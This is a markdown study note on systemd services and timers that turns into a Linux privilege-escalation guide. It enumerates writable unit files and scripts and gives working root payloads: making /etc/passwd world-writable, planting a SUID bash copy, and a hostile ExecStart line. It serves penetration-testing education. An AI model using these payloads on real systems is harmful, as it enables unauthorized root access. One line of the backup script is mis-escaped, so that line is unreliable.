# Systemd and Systemd Timers

**systemd** is the init system and service manager widely used in Linux distributions. It manages system startup, services, and various scheduled tasks through unit files such as service and timer units.

## Systemd Service Files

A **.service** file defines how a service (a background task) runs. Example structure of a service file `/etc/systemd/system/backup.service`:

```bash
vim /etc/systemd/system/backup.service
```

```bash
[Unit]
Description=Backup Service
Wants=backup.timer
After=network.target

[Service]
Type=oneshot
ExecStart=/usr/local/bin/backup.sh
User=root
Group=root

[Install]
WantedBy=multi-user.target

```

- `ExecStart` specifies the command or script to run.

- `User` and `Group` define the user context (root in this example).

## Backup Script Example

- Example script `/usr/local/bin/backup.sh` run by the service:

```bash
vim /usr/local/bin/backup.sh
```

```bash
#!/bin/bash

BACKUP_DIR="/backup"
SRC_DIR="/home"
LOG_FILE="/var/log/backup.log"

mkdir -p "$BACKUP_DIR"
tar -czf "$BACKUP_DIR/backup-$(date +%F).tar.gz" "$SRC_DIR" \&>> "\$LOG_FILE"
echo "Backup completed on $(date)" >> "$LOG_FILE"
```

- Permissions issue example:

```bash
chmod 777 /usr/local/bin/backup.sh
```

- This makes the script writable by any user, posing a security risk.

## Managing Services and Timers

- After creating or modifying service and timer files:

- Reload systemd configuration

```bash
systemctl daemon-reload
```

- Start service now

```bash
systemctl start backup.service
```

- Enable service on boot (optional)

```bash
systemctl enable backup.service
```

## Systemd Timer Example

To automate running the backup service, create a timer file `/etc/systemd/system/backup.timer`:

```bash
vim /etc/systemd/system/backup.timer
```


```bash
[Unit]
Description=Run Backup Service Every 1 Minute

[Timer]
OnBootSec=1min
OnUnitActiveSec=1min
Unit=backup.service
Persistent=true

[Install]
WantedBy=timers.target
```

- Enable and start the timer:

```bash
systemctl daemon-reload
```

```bash
systemctl enable backup.timer
```

```bash
systemctl start backup.timer

```

- Check timer status:

```bash
systemctl list-timers --all
```


## Privilege Escalation via Systemd Timers

- List all active timers:

```bash
systemctl list-timers --all
```

- Check user-level timers:

```bash
systemctl --user list-timers --all
```

- Find writable systemd service files indicating potential vulnerabilities:

```bash
find /etc/systemd/system -type f -writable 2>/dev/null
```

```bash
find /etc/systemd/system -type f -iname backup.timer
```

- Example attack vector: modifying writable script run by a root-owned service to escalate privileges, e.g., appending

```bash
echo 'chmod 777 /etc/passwd' >> /usr/local/bin/backup.sh
```

- This would grant write access to `/etc/passwd`, allowing unauthorized user modifications.


## Security Best Practices

- Avoid writable permissions on root-run service files or scripts.

- Regularly audit systemd services, timers, and associated scripts for inappropriate permissions.

- Use least privilege principles for running services if possible.

## Enumeration and exploitation for escalation

Two exploitable conditions: a **writable script** a root service's `ExecStart` runs, or a **writable unit file** whose `ExecStart` you can point at your own payload.

```bash
# root-owned services and the binaries they run
systemctl list-units --type=service --state=running
grep -R "ExecStart" /etc/systemd/system /lib/systemd/system 2>/dev/null

# writable unit files or the scripts they call
find /etc/systemd/system /lib/systemd/system -writable -type f 2>/dev/null
```

**Writable ExecStart script** — append a payload and wait for the timer/next start:

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /usr/local/bin/backup.sh
# on trigger: /tmp/rootbash -p  -> root
```

**Writable `.service`** — set `ExecStart` to your command, then (if you can start it, e.g. via a sudo rule) run it:

```ini
[Service]
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash'
```

```bash
systemctl daemon-reload && sudo systemctl start evil.service
```

If sudo permits `systemctl`/`systemd-run`, you can execute as root directly — see [At and Systemd Run Jobs](At-and-Systemd-Run-Jobs.md).


## Related
- [Cron (File Overwrite)](Cron-(File-Overwrite).md) — analogous scheduled-task escalation
- [Cron logs](Cron-logs.md) — discover scheduled jobs
- [pspy unprivileged Linux process snooping](../pspy-unprivileged-Linux-process-snooping.md) — detect timer-triggered processes
- [Linux Applications and Services Enumeration](../Linux-Applications-and-Services-Enumeration.md) — enumerate running services
- [Linux Privilege Escalation](../README.md) — parent privesc overview
